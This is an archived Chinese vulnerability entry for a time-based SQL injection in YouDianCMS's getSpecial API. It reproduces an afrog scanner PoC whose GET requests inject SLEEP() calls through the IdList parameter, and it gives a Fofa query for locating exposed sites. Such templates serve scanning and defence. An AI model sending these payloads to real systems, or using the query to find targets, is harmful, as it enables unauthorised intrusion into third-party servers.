---
title: 'youdian-cms-getspecial-sqli: YouDianCMS 友点系统 getSpecial SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 友点系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youdian-cms-getspecial-sqli.yaml
biupoc_url: https://poc.biu.life/ti/EyDJb8mqcEDlIkii-vMbCBsBzIE4A0FrljPVVcAT8aJZSX1bkLLux3xkK46_9TNrRy64lG9qszno6UhljWFAVR64bHJxxVYSm2jn5o8x33ToxIzuVHTogbcMqDY
references:
- https://cn-sec.com/archives/2504905.html
- https://www.ctfiot.com/163716.html
- https://blog.csdn.net/qq_51780583/article/details/139007326
- https://stack.chaitin.com/vuldb/detail/2ae58f3c-1f04-4085-ba51-9b794715f75b
- https://zhuanlan.zhihu.com/p/435735586
- https://cn-sec.com/archives/3317377.html
---

# youdian-cms-getspecial-sqli: YouDianCMS 友点系统 getSpecial SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EyDJb8mqcEDlIkii-vMbCBsBzIE4A0FrljPVVcAT8aJZSX1bkLLux3xkK46_9TNrRy64lG9qszno6UhljWFAVR64bHJxxVYSm2jn5o8x33ToxIzuVHTogbcMqDY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：友点系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

友点CMS存在getSpecial SQL注入漏洞，攻击者通过漏洞可以获取服务器权限。Fofa: app="友点建站-CMS" && product="友点建站-CMS"

## PoC

```yaml
id: youdian-cms-getspecial-sqli

info:
  name: YouDianCMS 友点系统 getSpecial SQL注入
  author: zan8in
  severity: critical
  verified: true
  description: |-
    友点CMS存在getSpecial SQL注入漏洞，攻击者通过漏洞可以获取服务器权限。
    Fofa: app="友点建站-CMS" && product="友点建站-CMS"
  reference:
    - https://mp.weixin.qq.com/s/oiNffCThHJsfLhePlZjTBA
  tags: youdian,cms,sqli
  created: 2024/02/26

rules:
  r0:
    request:
      method: GET
      path: /index.php/api/GetSpecial?debug=1&ChannelID=1&IdList=1,1%29%20and%20%28SELECT%20%2A%20FROM%20%28SELECT%28SLEEP%2810%29%29%29A
    expression: response.status == 200 && response.body.bcontains(b'"Data":') && response.body.bcontains(b'"Status":') && response.body.bcontains(b'"Message":') && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: /index.php/api/GetSpecial?debug=1&ChannelID=1&IdList=1,1%29%20and%20%28SELECT%20%2A%20FROM%20%28SELECT%28SLEEP%286%29%29%29A
    expression: response.status == 200 && response.body.bcontains(b'"Data":') && response.body.bcontains(b'"Status":') && response.body.bcontains(b'"Message":') && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: GET
      path: /index.php/api/GetSpecial?debug=1&ChannelID=1&IdList=1,1%29%20and%20%28SELECT%20%2A%20FROM%20%28SELECT%28SLEEP%2810%29%29%29A
    expression: response.status == 200 && response.body.bcontains(b'"Data":') && response.body.bcontains(b'"Status":') && response.body.bcontains(b'"Message":') && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: GET
      path: /index.php/api/GetSpecial?debug=1&ChannelID=1&IdList=1,1%29%20and%20%28SELECT%20%2A%20FROM%20%28SELECT%28SLEEP%286%29%29%29A
    expression: response.status == 200 && response.body.bcontains(b'"Data":') && response.body.bcontains(b'"Status":') && response.body.bcontains(b'"Message":') && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_youdian-cms-getspecial-sqli-youdiancms-友点系统-getspecial-sql注入.yaml`](../../pocs/2025/2025_youdian-cms-getspecial-sqli-youdiancms-友点系统-getspecial-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youdian-cms-getspecial-sqli.yaml
- https://cn-sec.com/archives/2504905.html
- https://www.ctfiot.com/163716.html
- https://blog.csdn.net/qq_51780583/article/details/139007326
- https://stack.chaitin.com/vuldb/detail/2ae58f3c-1f04-4085-ba51-9b794715f75b
- https://zhuanlan.zhihu.com/p/435735586
- https://cn-sec.com/archives/3317377.html
